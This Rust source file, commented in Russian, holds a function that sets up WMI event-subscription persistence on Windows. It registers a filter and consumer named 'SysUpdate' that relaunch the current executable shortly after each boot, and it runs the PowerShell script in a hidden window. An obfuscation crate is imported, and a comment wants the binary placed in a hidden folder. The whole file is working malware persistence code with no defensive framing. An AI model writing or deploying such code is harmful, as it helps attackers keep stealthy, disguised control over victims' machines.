use std::process::Command;
use obfstr::obfstr;

pub fn setup_wmi_persistence() {
    // Путь к нашему exe (в идеале он должен быть в скрытой папке)
    let exe_path = std::env::current_exe().unwrap_or_default();
    let path_str = exe_path.to_str().unwrap_or_default();

    // Создаем WMI подписку на событие загрузки системы (через powershell)
    let ps_script = format!(
        r#"
        $filter = Set-WmiInstance -Class __EventFilter -Namespace "root\subscription" -Arguments @{{Name="SysUpdate"; EventNameSpace="root\cimv2"; QueryLanguage="WQL"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 120 AND TargetInstance.SystemUpTime < 180"}}
        $consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace "root\subscription" -Arguments @{{Name="SysUpdate"; CommandLineTemplate="{}"}}
        Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\subscription" -Arguments @{{Filter=$filter; Consumer=$consumer}}
        "#, path_str
    );

    // Выполняем скрыто
    Command::new("powershell")
        .args(&["-WindowStyle", "Hidden", "-NoProfile", "-Command", &ps_script])
        .spawn()
        .ok();
}
